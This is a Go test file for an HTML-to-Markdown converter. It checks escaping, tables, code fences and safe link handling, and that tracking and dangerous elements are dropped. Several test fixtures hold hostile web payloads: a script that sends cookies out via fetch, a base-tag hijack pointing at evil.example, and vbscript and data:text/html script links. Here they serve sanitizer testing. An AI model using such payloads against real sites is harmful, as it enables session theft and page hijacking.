package html2md

import (
	"html"
	"strings"
	"testing"
)

func TestConvertRepeatedSameInputStable(t *testing.T) {
	first := Convert(escapeFixture)
	second := Convert(escapeFixture)
	if first.Markdown != second.Markdown {
		t.Fatalf("同一输入重复转换结果不一致:\nfirst:\n%s\nsecond:\n%s", first.Markdown, second.Markdown)
	}
	md := first.Markdown
	// HTML 实体只解码一次，输出中不得出现双重实体
	assertNotContains(t, md, "&amp;amp;")
	assertNotContains(t, md, "&lt;lt;")
	// 实体解码后的原始字符保留
	assertContains(t, md, "A & B < C > D")
	// 用户文本中的 Markdown 特殊字符被单次转义，不会被当成语法
	assertContains(t, md, `Price \*x\* and \_y\_ and \[z\]`)
	assertContains(t, md, "\\`code\\`")
	assertContains(t, md, `a\\b`)
	// 行首 “# ” 被保护，不会映射成标题
	assertContains(t, md, `\# 不是标题`)
	if first.Stats.Headings != 0 {
		t.Errorf("行首 # 文本不应产生标题计数，得到 %d", first.Stats.Headings)
	}
}

func TestConvertNoDoubleEscapeOnPreviewRoundTrip(t *testing.T) {
	// 模拟预览渲染器把 Markdown 转成 HTML（实体转义）后再次进入转换管线。
	once := Convert(escapeFixture)
	previewHTML := "<p>" + html.EscapeString(once.Markdown) + "</p>"
	again := Convert(previewHTML)
	if strings.Contains(again.Markdown, "&amp;amp;") {
		t.Fatalf("回灌转换出现双重实体转义:\n%s", again.Markdown)
	}
	if !strings.Contains(again.Markdown, "A & B") {
		t.Fatalf("回灌后普通文本丢失或被转义:\n%s", again.Markdown)
	}
}

func TestConvertTrackingVariants(t *testing.T) {
	cases := []struct {
		name     string
		html     string
		wantCode string
		wantTag  string
	}{
		{"hidden属性", `<div hidden><span>x</span></div>`, "invisible-hidden", "div"},
		{"display none", `<span style="DISPLAY:NONE">x</span>`, "invisible-display-none", "span"},
		{"visibility hidden", `<p style="visibility:hidden">x</p>`, "invisible-visibility-hidden", "p"},
		{"opacity zero", `<div style="opacity:0">x</div>`, "invisible-opacity-zero", "div"},
		{"1px像素", `<img src="/i.gif" width="1" height="1" alt="">`, "tracking-pixel-size", "img"},
		{"跟踪URL", `<img src="https://c.example.com/beacon?id=1" alt="">`, "tracking-url", "img"},
		{"跟踪类名", `<img class="gtm-pixel" src="/x.png" alt="">`, "tracking-marker", "img"},
		{"脚本", `<script>fetch('//e/'+document.cookie)</script>`, "dangerous-script", "script"},
		{"object", `<object data="https://e/x.swf"></object>`, "dangerous-plugin", "object"},
		{"base劫持", `<base href="https://evil.example/">`, "dangerous-head-meta", "base"},
		{"vbscript链接", `<a href="vbscript:msgbox(1)">v</a>`, "unsafe-url-scheme", "a"},
		{"data html链接", `<a href="data:text/html,<script>alert(1)</script>">d</a>`, "unsafe-url-scheme", "a"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			r := Convert(tc.html)
			var found *DropRecord
			for i := range r.Dropped {
				if r.Dropped[i].ReasonCode == tc.wantCode && r.Dropped[i].Tag == tc.wantTag {
					found = &r.Dropped[i]
					break
				}
			}
			if found == nil {
				codes := []string{}
				for _, d := range r.Dropped {
					codes = append(codes, d.Tag+":"+d.ReasonCode)
				}
				t.Fatalf("未找到 %s/%s 处置记录，实际: %v", tc.wantTag, tc.wantCode, codes)
			}
			if found.Reason == "" || found.Path == "" {
				t.Errorf("原因或定位路径为空: %+v", found)
			}
			// 危险协议字符串不得原样出现在 Markdown 链接目标中
			if strings.Contains(r.Markdown, "vbscript:") || strings.Contains(r.Markdown, "data:text/html") {
				t.Errorf("危险协议泄漏到 Markdown:\n%s", r.Markdown)
			}
		})
	}
}

func TestConvertTableWithoutHeaderUsesFirstRow(t *testing.T) {
	in := `<table>
<tr><td>A</td><td>B</td></tr>
<tr><td>1</td><td>2</td></tr>
</table>`
	r := Convert(in)
	assertContains(t, r.Markdown, "| A | B |")
	assertContains(t, r.Markdown, "| --- | --- |")
	assertContains(t, r.Markdown, "| 1 | 2 |")
}

func TestConvertNestedCodeFence(t *testing.T) {
	in := "<pre><code>```\ninner\n```\n</code></pre>"
	r := Convert(in)
	assertContains(t, r.Markdown, "````\n```\ninner\n```\n````")
}

func TestConvertSafeURLSchemes(t *testing.T) {
	in := `<p>
<a href="https://a.example/x?y=1&amp;z=2">https</a>
<a href="mailto:a@example.com">mail</a>
<a href="/relative/path">rel</a>
<a href="#section">anchor</a>
<img src="data:image/png;base64,AAAA" alt="d">
</p>`
	r := Convert(in)
	assertContains(t, r.Markdown, "[https](https://a.example/x?y=1&z=2)")
	assertContains(t, r.Markdown, "[mail](mailto:a@example.com)")
	assertContains(t, r.Markdown, "[rel](/relative/path)")
	assertContains(t, r.Markdown, "[anchor](#section)")
	assertContains(t, r.Markdown, "![d](data:image/png;base64,AAAA)")
	if len(r.Dropped) != 0 {
		t.Errorf("安全内容不应产生丢弃记录，得到 %+v", r.Dropped)
	}
}
